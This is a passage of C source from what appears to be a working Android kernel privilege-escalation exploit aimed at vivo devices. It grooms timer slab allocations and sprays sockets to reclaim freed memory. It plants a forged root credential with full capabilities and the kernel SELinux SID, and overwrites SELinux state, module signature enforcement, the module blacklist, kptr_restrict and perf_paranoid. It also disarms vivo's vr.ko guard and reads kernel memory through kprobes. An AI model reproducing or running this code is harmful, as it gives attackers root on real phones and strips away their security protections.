    if (write(ack_p[1], "A", 1) != 1)
        logf("[-] ack failed\n");
    int etid = 0;
    if (read(tid_p[0], &etid, sizeof(etid)) != sizeof(etid))
        logf("[-] exec tid not received\n");

    /*
     * Capture the timer allocations while the exec thread waits at the
     * pick gate.  Strict (vivo) plants require every timer allocation: the
     * parent's index is the child's g_timers[] index.  Legacy paths keep the
     * original single capture.
     */
    g_palloc_n = 0;
    g_palloc_seq = 0;
    if (strict)
    {
        for (int attempt = 0; attempt < 8 && nrec < NTIMERS; attempt++)
        {
            int got;

            usleep(20000);
            n = read_cpu(g_cpu, raw, 48u << 20);
            if (n <= 0)
                continue;
            {
                int before = nrec;

                scan_page_allocs(raw, (size_t)n);
                got = scan_timer_allocs(raw, (size_t)n, etid,
                                        timers + nrec, NTIMERS - nrec,
                                        &site0);
                nrec += got;
                (void)before;
            }
        }
    }
    else
    {
        n = read_cpu(g_cpu, raw, 48u << 20);
        if (n > 0)
        {
            scan_page_allocs(raw, (size_t)n);
            nrec = scan_timer_allocs(raw, (size_t)n, etid, timers, NTIMERS,
                                     &site0);
        }
    }

    if (strict)
    {
        int max_own = TIMER_ALLOC ? (int)(SLAB_SIZE / TIMER_ALLOC) : 0;
        int nslab = 0;

        if ((mode == PLANT_VRTP && !VR_TP_FUNCS_STATIC) ||
            (mode == PLANT_SIGCHK && !SIG_ENFORCE_STATIC) ||
            (mode == PLANT_BLACKLIST && !MODULE_BLACKLIST_STATIC) ||
            (mode == PLANT_KPTR && !KPTR_RESTRICT_STATIC) ||
            (mode == PLANT_PERF && !PERF_PARANOID_STATIC) ||
            (mode == PLANT_NOTIFY && !MODULE_NOTIFY_LIST_STATIC) ||
            (mode == PLANT_SELINUX && !SELINUX_STATE_STATIC) ||
            (mode == PLANT_PTR && !target))
        {
            plant_reject(T, pick_w,
                         "[-] plant%d mode=%s missing conf symbol\n",
                         tag, plant_mode_name(mode));
            return;
        }
        if (nrec != NTIMERS || !site0)
        {
            plant_reject(T, pick_w,
                         "[-] plant%d captured=%d expected=%d; refusing to "
                         "pick (site=%#llx)\n", tag, nrec, NTIMERS, site0);
            return;
        }
        for (int i = 0; i < nrec; i++)
        {
            if (((timers[i] & SLAB_OFF_MASK) % TIMER_ALLOC) != 0)
            {
                plant_reject(T, pick_w,
                             "[-] plant%d misaligned timer address %#llx "
                             "(alloc=%#llx)\n", tag, timers[i],
                             (unsigned long long)TIMER_ALLOC);
                return;
            }
        }
        {
            unsigned long long dup = 0;

            for (int i = 0; i < nrec && !dup; i++)
                for (int j = i + 1; j < nrec; j++)
                    if (timers[i] == timers[j])
                    {
                        dup = timers[i];
                        break;
                    }
            if (dup)
            {
                plant_reject(T, pick_w,
                             "[-] plant%d duplicate timer address %#llx; "
                             "refusing to pick\n", tag, dup);
                return;
            }
        }
        for (int i = 0; i < nrec; i++)
        {
            unsigned long long base = timers[i] & SLAB_MASK;
            int si;

            for (si = 0; si < nslab; si++)
                if (slab_base_arr[si] == base)
                    break;
            if (si == nslab)
            {
                slab_base_arr[si] = base;
                slab_cnt[si] = 0;
                nslab++;
            }
            slab_cnt[si]++;
        }
        for (int i = 0; i < nrec; i++)
        {
            unsigned long long base = timers[i] & SLAB_MASK;

            own[i] = 0;
            for (int si = 0; si < nslab; si++)
                if (slab_base_arr[si] == base)
                {
                    own[i] = slab_cnt[si];
                    break;
                }
        }
        if (mode == PLANT_PTR)
        {
            for (int pass = 0; pass < 3 && pick < 0; pass++)
            {
                for (int i = 0; i < nrec; i++)
                {
                    unsigned long long cand_a = timers[i] + node_off;
                    unsigned long long cand_pfn;
                    unsigned long long cand_slab;

                    if (!(cand_a & 0x10000ULL))
                        continue;
                    if (pass == 0 && !(cand_a & (1ULL << 21)))
                        continue;
                    if (pass < 2 && (cand_a & (1ULL << 33)))
                        continue;
                    if (own[i] != max_own)
                        continue;
                    cand_pfn = (timers[i] - g_base) >> PAGE_SHIFT;
                    cand_slab = cand_pfn &
                                ~((1ULL << SLAB_ORDER) - 1);
                    if (pass < 2 && !slab_alloc_seen(cand_slab))
                        continue;
                    if (pre_alloc_covered(cand_pfn, cand_slab, etid))
                        continue;
                    pick = i;
                    V = timers[i];
                    A = cand_a;
                    break;
                }
            }
        }
        else
        {
            pick = VICTIM_IDX;
            if (pick < nrec)
            {
                V = timers[pick];
                A = V + node_off;
                pfn = (V - g_base) >> PAGE_SHIFT;
                slab_pfn = pfn & ~((1ULL << SLAB_ORDER) - 1);
                if (own[pick] != max_own ||
                    pre_alloc_covered(pfn, slab_pfn, etid))
                    pick = -1;
            }
            else
                pick = -1;
        }
        if (pick < 0)
        {
            plant_reject(T, pick_w,
                         "[-] plant%d no usable victim (mode=%d recs=%d "
                         "max_own=%d)\n", tag, mode, nrec, max_own);
            return;
        }
        if (((V & (PAGE - 1)) + node_off + 24) > PAGE)
        {
            plant_reject(T, pick_w,
                         "[-] plant%d node crosses page (V=%#llx)\n", tag,
                         V);
            return;
        }
        slab_own = own[pick];
        pfn = (V - g_base) >> PAGE_SHIFT;
        v_pfn = pfn;
        slab_pfn = v_pfn & ~((1ULL << SLAB_ORDER) - 1);
        g_slide = site0 - STATIC_TIMER_SITE;
        if (mode == PLANT_SELINUX ||
            (g_selinux_target && mode == PLANT_ZERO))
            target = SELINUX_STATE_STATIC + g_slide - 7;
        else if (mode == PLANT_VRTP)
            target = VR_TP_FUNCS_STATIC + g_slide;
        else if (mode == PLANT_SIGCHK)
            target = SIG_ENFORCE_STATIC + g_slide - 7;
        else if (mode == PLANT_BLACKLIST)
            target = MODULE_BLACKLIST_STATIC + g_slide;
        else if (mode == PLANT_KPTR)
            target = KPTR_RESTRICT_STATIC + g_slide;
        else if (mode == PLANT_PERF)
            target = PERF_PARANOID_STATIC + g_slide;
        else if (mode == PLANT_NOTIFY)
            target = MODULE_NOTIFY_LIST_STATIC + g_slide +
                     MODULE_NOTIFY_HEAD;
        logf("[+] plant%d kind=%d pick=%d V=%#llx A=%#llx target=%#llx "
             "pfn=%#llx slab=%#llx slide=%#llx recs=%d slab_own=%d/%d\n",
             tag, mode, pick + 1, V, A, target, pfn, slab_pfn, g_slide,
             nrec, slab_own, max_own);
    }
    else
    {
        unsigned long long vslab;

        if (!nrec || !site0)
        {
            plant_reject(T, pick_w,
                         "[-] plant%d victim not captured (recs=%d)\n", tag,
                         nrec);
            return;
        }
        {
            int ns = 0, np = 0;
            unsigned long long base;

            base = plant_base(raw, (size_t)n, etid, timers, nrec, &ns, &np);
            if (!base)
                base = g_base;
            if (!base || base < LINEAR_MIN || base > LINEAR_MAX)
            {
                plant_reject(T, pick_w,
                             "[-] plant%d bad base=%#llx ns=%d np=%d "
                             "recs=%d\n", tag, base, ns, np, nrec);
                return;
            }
            g_base = base;
            for (int i = 0; i < nrec; i++)
                if (timers[i] >= base && timers[i] < LINEAR_MAX)
                    kept[nkeep++] = timers[i];
            logf("[+] plant%d base=%#llx slabs=%d pfns=%d recs=%d "
                 "kept=%d\n", tag, base, ns, np, nrec, nkeep);
        }
        if (nkeep <= VICTIM_IDX)
        {
            plant_reject(T, pick_w,
                         "[-] plant%d victim index missing (kept=%d)\n", tag,
                         nkeep);
            return;
        }
        V = kept[VICTIM_IDX];
        vslab = V & SLAB_MASK;
        if (((V & SLAB_OFF_MASK) % TIMER_ALLOC) != 0)
        {
            plant_reject(T, pick_w,
                         "[-] plant%d victim offset %#llx is not a multiple "
                         "of timer_alloc=%#llx (order=%u size=%#llx): wrong "
                         "slab geometry for this kernel\n", tag,
                         V & SLAB_OFF_MASK, (unsigned long long)TIMER_ALLOC,
                         SLAB_ORDER, (unsigned long long)SLAB_SIZE);
            res->retry = 1;
            return;
        }
        for (int i = 0; i < nkeep; i++)
            if ((kept[i] & SLAB_MASK) == vslab)
                slab_own++;
        {
            unsigned long long bpfn = 0;

            if (pair_slab_pfn(raw, (size_t)n, etid, site0, vslab, &bpfn))
            {
                logf("[+] plant%d pair pfn=%#llx base_vote=%#llx "
                     "pair_base=%#llx agree=%d\n", tag, bpfn, g_base,
                     vslab - (bpfn << PAGE_SHIFT),
                     (vslab - (bpfn << PAGE_SHIFT)) == g_base);
                pfn = bpfn;
            }
            else
            {
                pfn = (V - g_base) >> PAGE_SHIFT;
                logf("[+] plant%d pair missing; base pfn=%#llx\n", tag, pfn);
            }
        }
        slab_pfn = pfn & ~((1ULL << SLAB_ORDER) - 1);
        v_pfn = slab_pfn;
        g_slide = site0 - STATIC_TIMER_SITE;
        if (g_selinux_target)
            target = SELINUX_STATE_STATIC + g_slide - 7;
        A = V + node_off;
        pick = VICTIM_IDX;
        logf("[+] plant%d mode=%s V=%#llx node=%#llx target=%#llx pfn=%#llx "
             "slab=%#llx slide=%#llx recs=%d slab_own=%d base=%#llx\n",
             tag, plant_mode_name(mode), V, V + node_off, target, pfn,
             slab_pfn, g_slide, nrec, slab_own, g_base);
    }

    {
        int go_pick = pick + 1;

        if (write(pick_w, &go_pick, sizeof(go_pick)) != sizeof(go_pick))
        {
            close(pick_w);
            if (g_timer_go_w >= 0)
            {
                close(g_timer_go_w);
                g_timer_go_w = -1;
            }
            trace_stop();
            waitpid(T, NULL, 0);
            logf("[-] plant%d gate write failed; aborted before exec\n", tag);
            return;
        }
        close(pick_w);
        pick_w = -1;
    }

    if (use_nodes)
    {
        size_t maxlen = (size_t)8 * PAGE;

        if (maxlen > 32768)
            maxlen = 32768;
        g_spray_len = maxlen;
        payload = calloc(1, maxlen);
        if (!payload)
        {
            if (g_timer_go_w >= 0)
            {
                close(g_timer_go_w);
                g_timer_go_w = -1;
            }
            waitpid(T, NULL, 0);
            return;
        }
        build_nodes(payload, maxlen, V, A, target, mode);
        slab_usage("pre-exec");
        logf("[+] plant%d mode=%s V=%#llx node=%#llx A=%#llx target=%#llx "
             "pfn=%#llx slab=%#llx slide=%#llx recs=%d slab_own=%d "
             "base=%#llx\n",
             tag, plant_mode_name(mode), V, V + node_off, A, target, pfn,
             slab_pfn, g_slide, nrec, slab_own, g_base);
    }
    else
    {
        size_t off = (size_t)((V & SLAB_OFF_MASK) + node_off);

        g_spray_len = SOCKBUF;
        payload = malloc(SOCKBUF);
        if (!payload)
        {
            if (g_timer_go_w >= 0)
            {
                close(g_timer_go_w);
                g_timer_go_w = -1;
            }
            waitpid(T, NULL, 0);
            return;
        }
        if (mode == PLANT_FAKE)
        {
            unsigned long long page = V & SLAB_MASK;
            size_t cb = off + FAKE_CRED_OFF;   /* fake cred base */
            size_t p = cb;
            unsigned long long *c = (unsigned long long *)(payload + cb);
            size_t blob = 0;
            size_t cand[] = {SLAB_SIZE - 0x100, SLAB_SIZE / 2,
                             SLAB_SIZE - SLAB_SIZE / 4, SLAB_SIZE / 4,
                             0x100, 0x0};
            int fit = 0;

            if (p + CRED_SIZE > SLAB_SIZE)
            {
                logf("[-] plant%d fake cred spills p=%#zx; retryable\n",
                     tag, p);
                if (g_timer_go_w >= 0)
                {
                    close(g_timer_go_w);
                    g_timer_go_w = -1;
                }
                waitpid(T, NULL, 0);
                free(payload);
                payload = NULL;
                res->retry = 1;
                return;
            }
            for (size_t i = 0; i < sizeof(cand) / sizeof(cand[0]); i++)
            {
                size_t b = cand[i];

                if (b + 0x40 > SLAB_SIZE)
                    continue;
                if (b + 0x40 <= off || cb + CRED_SIZE <= b)
                {
                    blob = b;
                    fit = 1;
                    break;
                }
            }
            if (!fit)
            {
                if (g_timer_go_w >= 0)
                {
                    close(g_timer_go_w);
                    g_timer_go_w = -1;
                }
                waitpid(T, NULL, 0);
                free(payload);
                payload = NULL;
                res->retry = 1;
                return;
            }
            build_payload(payload, off, V + TIMER_NODE_OFF + FAKE_CRED_OFF,
                          target);
            c[0] = 0x0000000000000001ULL; /* usage=1 */
            c[1] = 0; /* uid/gid (6.6) or gid/suid (6.1) */
            c[2] = 0; /* suid/sgid or sgid/euid */
            c[3] = 0; /* euid/egid */
            c[4] = 0; /* fsuid/fsgid, plus securebits on 6.1 */
            {
                size_t ci = FAKE_CAPS_OFF / 8;

                if (ci > 5) /* 6.6: clear the securebits word separately */
                    c[5] = 0;
                for (int i = 0; i < 5; i++)
                    c[ci + i] = FULLCAP; /* inh/prm/eff/bset/ambient */
            }
            *(unsigned long long *)(payload + cb + FAKE_SECURITY_OFF) =
                page + blob; /* security */
            *(unsigned long long *)(payload + cb + FAKE_USER_OFF) =
                ROOT_USER_STATIC + g_slide;
            *(unsigned long long *)(payload + cb + FAKE_USER_NS_OFF) =
                INIT_USER_NS_STATIC + g_slide;
            *(unsigned long long *)(payload + cb + FAKE_UCOUNTS_OFF) =
                INIT_UCOUNTS_STATIC + g_slide;
            *(unsigned long long *)(payload + cb + FAKE_GROUPS_OFF) =
                INIT_GROUPS_STATIC + g_slide;
            for (int i = 0; i < 8; i++)
                *(unsigned int *)(payload + blob + SELINUX_BLOB_OFF +
                                  i * 4) = SELINUX_SID_KERNEL;
            logf("[+] plant%d fake cred node=%#zx cb=%#zx blob=%#zx "
                 "sec=%#llx\n", tag, off, cb, blob, page + blob);
        }
        else
        {
            build_payload(payload, off, 0, target);
        }
        slab_usage("pre-exec");
        logf("[+] plant%d mode=%s V=%#llx node=%#llx fake=%#llx "
             "target=%#llx pfn=%#llx slab=%#llx slide=%#llx recs=%d "
             "slab_own=%d base=%#llx\n",
             tag, plant_mode_name(mode), V, V + node_off,
             mode == PLANT_FAKE ? V + node_off + FAKE_CRED_OFF : 0, target,
             pfn, slab_pfn, g_slide, nrec, slab_own, g_base);
    }

    trace_start();
    logf("[+] plant%d trace restarted for pfn=%#llx\n", tag, slab_pfn);

    atomic_store(&g_burst, 0);
    atomic_store(&g_burst2, 0);
    atomic_store(&g_stop_spray, 0);
    atomic_store(&g_free_seen, 0);
    atomic_store(&g_send_ok, 0);
    atomic_store(&g_send_err, 0);
    watch.raw = raw;
    watch.pfn = slab_pfn;
    watch.v_pfn = use_nodes ? v_pfn : slab_pfn;
    watch.cover = use_nodes;
    watch.start_ms = now_ms();
    atomic_store(&watch.stop, 0);
    atomic_store(&watch.force_free, 0);
    atomic_store(&watch.free_seen, 0);
    atomic_store(&watch.hit, 0);
    pthread_create(&watch_th, NULL, reclaim_watcher, &watch);
    {
        int per = g_pool_n / SPRAY_THREADS;

        for (int i = 0; i < SPRAY_THREADS; i++)
        {
            args[i].payload = payload;
            args[i].sock_first = i * per;
            args[i].sock_count = per;
            args[i].cpu = i;
            args[i].idx = i;
            atomic_store(&g_spray_tids[i], -1);
            pthread_create(&th[i], NULL, spray_thread, &args[i]);
        }
    }
    if (g_cfg.pcp_free)
        slab_base = slab_active();
    atomic_store(&g_burst, 1);
    if (g_timer_go_w >= 0)
    {
        if (write(g_timer_go_w, "x", 1) != 1)
            logf("[-] timer go failed\n");
        close(g_timer_go_w);
        g_timer_go_w = -1;
    }

    siginfo_t si;
    if (wait_zombie(T, &si))
    {
        atomic_store(&g_stop_spray, 1);
        atomic_store(&g_burst2, 1);
        for (int i = 0; i < SPRAY_THREADS; i++)
            pthread_join(th[i], NULL);
        stop_watch(&watch, watch_th);
        trace_stop();
        logf("[-] plant%d no zombie; holding child\n", tag);
        g_held++;
        return;
    }
    logf("[+] plant%d target=%d etid=%d zombie code=%d status=%d\n",
         tag, T, etid, si.si_code, si.si_status);
    if (si.si_code != CLD_KILLED)
    {
        atomic_store(&g_stop_spray, 1);
        atomic_store(&g_burst2, 1);
        for (int i = 0; i < SPRAY_THREADS; i++)
            pthread_join(th[i], NULL);
        stop_watch(&watch, watch_th);
        trace_stop();
        if (si.si_code == CLD_EXITED)
        {
            int st = 0;

            waitpid(T, &st, 0);
            logf("[-] plant%d exec succeeded (status=%d); retryable\n",
                 tag, si.si_status);
            res->retry = 1;
            free(payload);
            return;
        }
        logf("[-] plant%d reap status not SIGKILL; holding zombie\n", tag);
        g_held++;
        return;
    }
    atomic_store(&g_burst, 1);
    if (g_cfg.pcp_free)
    {
        long t0 = now_ms();
        long now = slab_base;

        while (slab_base > 0 && now > 0 &&
               now > slab_base - 2000 && now_ms() - t0 < 30000)
        {
            usleep(20000);
            now = slab_active();
        }
        logf("[+] plant%d pcp reclaim go (slab %ld -> %ld, %ldms)\n",
             tag, slab_base, now, now_ms() - t0);
        atomic_store(&watch.force_free, 1);
    }
    atomic_store(&g_burst2, 1);
    long t1 = now_ms();

    while (!atomic_load(&watch.hit) && now_ms() - t1 < 15000)
        usleep(1000);
    atomic_store(&g_stop_spray, 1);
    atomic_store(&g_burst2, 1);
    for (int i = 0; i < SPRAY_THREADS; i++)
        pthread_join(th[i], NULL);
    stop_watch(&watch, watch_th);
    trace_stop();
    free_seen = atomic_load(&watch.free_seen);
    int hit = atomic_load(&watch.hit);
    for (int cpu = 0; cpu < 8 && !hit; cpu++)
    {
        long m = read_fd(g_rawfd[cpu], raw, 32u << 20);

        if (m > 0)
            scan_reclaim_cover(raw, (size_t)m, slab_pfn,
                               use_nodes ? v_pfn : slab_pfn, use_nodes,
                               &free_seen, &hit);
    }
    if (free_seen)
        logf("[+] plant%d free at %ldms send ok=%ld err=%ld\n",
             tag, watch.free_ms, atomic_load(&g_send_ok),
             atomic_load(&g_send_err));
    logf("[+] plant%d free_seen=%d burst hit=%d after %ldms send ok=%ld "
         "err=%ld\n", tag, free_seen, hit, now_ms() - t1,
         atomic_load(&g_send_ok), atomic_load(&g_send_err));
    if (!hit)
    {
        logf("[-] plant%d burst missed; holding zombie\n", tag);
        g_held++;
        res->retry = 1;
        return;
    }

    usleep(1000);
    logf("[+] plant%d reaping T=%d node=%#llx mode=%s payload_off=%#zx "
         "target=%#llx\n", tag, T, V + node_off, plant_mode_name(mode),
         (size_t)((V & SLAB_OFF_MASK) + node_off), target);
    int st = 0;
    waitpid(T, &st, 0);
    logf("[+] plant%d reaped status=%#x\n", tag, st);
    res->V = V;
    res->A = (mode == PLANT_FAKE) ? V + node_off + FAKE_CRED_OFF
                                  : V + node_off;
    res->slab_pfn = slab_pfn;
    res->ok = 1;
    if (mode == PLANT_FAKE)
    {
        g_fake_pinned = 1;
        logf("[+] fake cred page pinned (pool held)\n");
    }
    logf("[+] plant%d write mode=%s target=%#llx\n", tag,
         plant_mode_name(mode), target);
    free(payload);
}

/*
 * vivo's vr.ko hooks syscall exit and kills a task that reaches uid 0
 * through the planted cred.  Clear the __tracepoint_sys_exit funcs pointer
 * (static_assert offset 0x48) with the same rbtree write primitive before
 * any uid/euid or capability plant, so the child can wake and report.
 * Only runs when the profile carries the symbol; every other profile skips
 * this unchanged.
 */
static void vr_neutralize(unsigned char *raw)
{
    struct plant_res r;
    int a;

    if (!VR_TP_FUNCS_STATIC)
    {
        logf("[vr] no vr.ko guard on this kernel; nothing to neutralise\n");
        return;
    }
    memset(&r, 0, sizeof(r));
    for (a = 0; a < 6; a++)
    {
        memset(&r, 0, sizeof(r));
        logf("[+] vr.ko tracepoint disarm attempt %d/6\n", a + 1);
        pool_reset();
        run_plant(0, 1, PLANT_VRTP, &r, raw);
        if (r.ok)
            break;
    }
    logf("[vr] sys_exit probe %s (target=%#llx slide=%#llx)\n",
         r.ok ? "DISARMED" : "STILL ARMED (plant missed)",
         VR_TP_FUNCS_STATIC + g_slide, g_slide);
}

/*
 * Dry run of the whole plant pipeline: capture V, pick the victim index,
 * pair the slab with its page and confirm our spray reclaimed it.  The
 * victim timer was never armed in this mode, so no stale rb_node exists and
 * the child can be reaped normally.  Safe to run without a reboot.
 */
static void run_probe(unsigned char *raw)
{
    unsigned long long ptrs[NTIMERS], kept[NTIMERS];
    unsigned long long site0 = 0, V, vslab, pfn = 0;
    int ready_p[2], ack_p[2], tid_p[2];
    int nkeep = 0, nrec, slab_own = 0;

    if (pipe(ready_p) || pipe(ack_p) || pipe(tid_p))
        return;
    pid_t T = fork();
    if (T < 0)
        return;
    if (T == 0)
    {
        close(ready_p[0]);
        close(ack_p[1]);
        close(tid_p[0]);
        g_ready_w = ready_p[1];
        g_ack_r = ack_p[0];
        g_tid_w = tid_p[1];
        g_timer_go_r = -1;
        g_pick_r = -1;
        g_strict_plant = 0;
        run_target();
        _exit(115);
    }
    close(ready_p[1]);
    close(ack_p[0]);
    close(tid_p[1]);
    char ch;
    if (read(ready_p[0], &ch, 1) != 1)
    {
        logf("[-] probe trigger never ready\n");
        kill(T, SIGKILL);
        waitpid(T, NULL, 0);
        return;
    }
    trace_start();
    if (write(ack_p[1], "A", 1) != 1)
        logf("[-] probe ack failed\n");
    int etid = 0;
    if (read(tid_p[0], &etid, sizeof(etid)) != sizeof(etid))
        logf("[-] probe exec tid not received\n");

    long n = read_cpu(g_cpu, raw, 48u << 20);
    trace_stop();
    nrec = n > 0 ? scan_timer_allocs(raw, (size_t)n, etid, ptrs, NTIMERS,
                                     &site0)
                 : 0;
    if (nrec && site0)
    {
        unsigned long long base = plant_base(raw, (size_t)n, etid, ptrs, nrec,
                                             &slab_own, &slab_own);

        for (int i = 0; i < nrec; i++)
            if (ptrs[i] >= base && ptrs[i] < LINEAR_MAX)
                kept[nkeep++] = ptrs[i];
        logf("[probe] recs=%d site=%#llx slide=%#llx base=%#llx kept=%d\n",
             nrec, site0, site0 - STATIC_TIMER_SITE, base, nkeep);
        {
            int a264 = 0, a256 = 0, a128 = 0;

            for (int i = 0; i < nkeep; i++)
            {
                unsigned long long o = kept[i] & SLAB_OFF_MASK;

                if (o % 264 == 0)
                    a264++;
                if (o % 256 == 0)
                    a256++;
                if (o % 128 == 0)
                    a128++;
            }
            logf("[probe] align mod264=%d mod256=%d mod128=%d of %d\n",
                 a264, a256, a128, nkeep);
        }
        if (nkeep > VICTIM_IDX)
        {
            V = kept[VICTIM_IDX];
            vslab = V & SLAB_MASK;
            logf("[probe] V=%#llx off=%#llx node_off=%#llx fake=%#llx "
                 "mod264=%llu mod256=%llu\n", V, V & SLAB_OFF_MASK,
                 (V & SLAB_OFF_MASK) + TIMER_NODE_OFF, (V & SLAB_OFF_MASK) + TIMER_NODE_OFF + 0x18,
                 (V & SLAB_OFF_MASK) % 264, (V & SLAB_OFF_MASK) % 256);
            if (pair_slab_pfn(raw, (size_t)n, etid, site0, vslab, &pfn))
                logf("[probe] pair pfn=%#llx pair_base=%#llx agree=%d\n",
                     pfn, vslab - (pfn << PAGE_SHIFT),
                     (vslab - (pfn << PAGE_SHIFT)) == base);
            else
                logf("[probe] pair missing\n");
        }
        else
        {
            logf("[-] probe victim index missing (kept=%d)\n", nkeep);
        }
    }
    else
    {
        if (n > 0)
            explain_timer_scan(raw, (size_t)n, etid);
        logf("[-] probe victim not captured (recs=%d)\n", nrec);
    }
    kill(T, SIGKILL);
    waitpid(T, NULL, 0);
    logf("[probe] done; no timer armed, no stale node\n");
}

/*
 * vivo / KernelSU loader helpers.
 *
 * The child is exec'd without parsing the conf, so the parent resolves the
 * conf's module symbol addresses once and passes them in struct cve_go_msg.
 * Everything below is shared by the parent (ko_patch, status probes) and the
 * re-exec'd loader child (tracefs kprobe reader, BSP writes, finit_module).
 */
#ifndef SYS_finit_module
#define SYS_finit_module 273
#endif
#ifndef SYS_init_module
#define SYS_init_module 105
#endif

static int read_full(int fd, void *buf, size_t n)
{
    size_t got = 0;

    while (got < n)
    {
        ssize_t r = read(fd, (char *)buf + got, n - got);

        if (r <= 0)
            return -1;
        got += (size_t)r;
    }
    return 0;
}

static int read_text_file(const char *path, char *out, size_t cap)
{
    int fd, n;

    if (!cap)
        return -EINVAL;
    fd = open(path, O_RDONLY);
    if (fd < 0)
        return -errno;
    n = (int)read(fd, out, cap - 1);
    close(fd);
    if (n < 0)
        return -errno;
    out[n] = 0;
    return n;
}

static int read_int_file(const char *path)
{
    char buf[64];
    int n = read_text_file(path, buf, sizeof(buf));

    if (n < 0)
        return n;
    return atoi(buf);
}

static unsigned long long read_pid_status_hex(pid_t pid, const char *key)
{
    char line[256];
    char prefix[32];
    char path[64];
    unsigned long long value = 0;
    FILE *f;

    snprintf(path, sizeof(path), "/proc/%d/status", (int)pid);
    f = fopen(path, "r");
    if (!f)
        return 0;
    snprintf(prefix, sizeof(prefix), "%s:", key);
    while (fgets(line, sizeof(line), f))
        if (!strncmp(line, prefix, strlen(prefix)) &&
            sscanf(line + strlen(prefix), "%llx", &value) == 1)
            break;
    fclose(f);
    return value;
}

/* Environment for the re-exec'd child: keep the CVE_* handshake values that
 * the app/runner passes to the parent. */
static char **cve_child_env(void)
{
    static char *ep[16];
    static char buf[12][512];
    static const char *names[] = {
        "CVE_SO", "CVE_ROOT_SCRIPT", "CVE_KSU_MODE", "CVE_KSU_KO",
        "CVE_KSU_PATCHED", "CVE_KSU_SYMS", "CVE_KREL", "CVE_KSUD",
        "LEAK_ONLY"
    };
    int n = 0, b = 0;

    ep[n++] = (char *)"PATH=/system/bin:/system/xbin:/data/adb/ksu/bin";
    for (unsigned i = 0; i < sizeof(names) / sizeof(names[0]); i++)
    {
        const char *v = getenv(names[i]);

        if (!v || !*v)
            continue;
        snprintf(buf[b], sizeof(buf[b]), "%s=%s", names[i], v);
        ep[n++] = buf[b];
        b++;
    }
    ep[n] = (char *)NULL;
    return ep;
}

/* vivo BSP security policy interface (present only on newer OS builds). */
static int bsp_set(const char *name, const char *val)
{
    char p[160];
    char rb[128];
    struct stat st;
    int fd;
    ssize_t w, n;

    snprintf(p, sizeof(p), "/sys/kernel/bsp_security/%s", name);
    if (stat(p, &st) == 0)
        logf("[bsp] %s mode=%04o uid=%d gid=%d\n", name,
             st.st_mode & 07777, st.st_uid, st.st_gid);
    else
        logf("[bsp] %s stat errno=%d\n", name, errno);

    fd = open(p, O_WRONLY | O_CLOEXEC);
    if (fd < 0)
    {
        logf("[bsp] %s open(O_WRONLY) errno=%d\n", name, errno);
        return -1;
    }
    errno = 0;
    w = write(fd, val, strlen(val));
    logf("[bsp] %s <- %s ret=%zd errno=%d\n", name, val, w, errno);
    close(fd);

    fd = open(p, O_RDONLY | O_CLOEXEC);
    if (fd >= 0)
    {
        n = read(fd, rb, sizeof(rb) - 1);
        close(fd);
        if (n < 0)
            n = 0;
        rb[n] = 0;
        rb[strcspn(rb, "\r\n")] = 0;
        logf("[bsp] %s now = %s\n", name, rb);
    }
    return w < 0 ? -1 : 0;
}

static void ensure_debugfs(void)
{
    if (mkdir("/sys/kernel/debug", 0755) != 0 && errno != EEXIST)
        return;
    (void)mount("debugfs", "/sys/kernel/debug", "debugfs", 0, NULL);
}

#define RD_TRACE_ROOT "/sys/kernel/tracing"
#define RD_INST       RD_TRACE_ROOT "/instances/rd"
#define RD_KPROBE     RD_TRACE_ROOT "/kprobe_events"
#define RD_TRACE      RD_INST "/trace"

static int rd_ready;

static int rd_write(const char *path, const char *s)
{
    int fd = open(path, O_WRONLY | O_CLOEXEC);
    ssize_t w;
    int e;

    if (fd < 0)
    {
        logf("[rd] open %s errno=%d\n", path, errno);
        return -1;
    }
    errno = 0;
    w = write(fd, s, strlen(s));
    e = errno;
    close(fd);
    if (w != (ssize_t)strlen(s))
    {
        logf("[rd] write %s ret=%zd errno=%d\n", path, w, e);
        return -1;
    }
    return 0;
}

static int rd_setup(void)
{
    if (rd_ready)
        return 0;
    errno = 0;
    if (mkdir(RD_INST, 0700) != 0 && errno != EEXIST)
    {
        logf("[rd] mkdir %s errno=%d\n", RD_INST, errno);
        return -1;
    }
    if (rd_write(RD_INST "/buffer_size_kb", "64") != 0)
        return -1;
    if (rd_write(RD_INST "/tracing_on", "1") != 0)
        return -1;
    rd_ready = 1;
    logf("[rd] setup ok\n");
    return 0;
}

static int rd_batch(const unsigned long long *addrs, int n,
                    unsigned long long *out)
{
    static int seq;
    char line[1400];
    char path[192];
    char key[24];
    char *buf;
    int len, i, fd, got = 0, rc = -1;
    ssize_t w, r;

    if (n <= 0 || n > 32)
        return -1;
    if (rd_setup() != 0)
        return -1;

    seq++;
    len = snprintf(line, sizeof(line), "p:rd%d capable", seq);
    for (i = 0; i < n && len < (int)sizeof(line) - 48; i++)
        len += snprintf(line + len, sizeof(line) - len,
                        " w%d=@0x%llx", i, addrs[i]);
    len += snprintf(line + len, sizeof(line) - len, "\n");

    fd = open(RD_TRACE, O_WRONLY | O_CLOEXEC);
    if (fd >= 0)
    {
        (void)write(fd, "\n", 1);
        close(fd);
    }

    snprintf(path, sizeof(path), "-:rd%d\n", seq);
    fd = open(RD_KPROBE, O_WRONLY | O_CLOEXEC);
    if (fd >= 0)
    {
        (void)write(fd, path, strlen(path));
        close(fd);
    }

    fd = open(RD_KPROBE, O_WRONLY | O_CLOEXEC);
    if (fd < 0)
    {
        logf("[rd] kprobe_events open errno=%d\n", errno);
        return -1;
    }
    errno = 0;
    w = write(fd, line, strlen(line));
    {
        int e = errno;

        close(fd);
        if (w != (ssize_t)strlen(line))
        {
            logf("[rd] probe create ret=%zd errno=%d line='%s'\n",
                 w, e, line);
            return -1;
        }
    }

    snprintf(path, sizeof(path), RD_INST "/events/kprobes/rd%d/enable", seq);
    fd = open(path, O_WRONLY | O_CLOEXEC);
    if (fd < 0)
    {
        logf("[rd] enable open errno=%d path=%s\n", errno, path);
        goto del;
    }
    (void)write(fd, "1", 1);
    close(fd);

    (void)syscall(SYS_delete_module, "rd_probe", 0);
    usleep(2000);

    buf = malloc(1 << 20);
    if (!buf)
        goto disable;
    fd = open(RD_TRACE, O_RDONLY | O_CLOEXEC);
    if (fd < 0)
    {
        logf("[rd] trace open errno=%d\n", errno);
        free(buf);
        goto disable;
    }
    errno = 0;
    r = read(fd, buf, (1 << 20) - 1);
    {
        int e = errno;

        close(fd);
        if (r <= 0)
        {
            logf("[rd] trace read ret=%zd errno=%d\n", r, e);
            free(buf);
            goto disable;
        }
    }
    buf[r] = 0;

    for (i = 0; i < n; i++)
    {
        char *p, *end;

        snprintf(key, sizeof(key), "w%d=", i);
        p = strstr(buf, key);
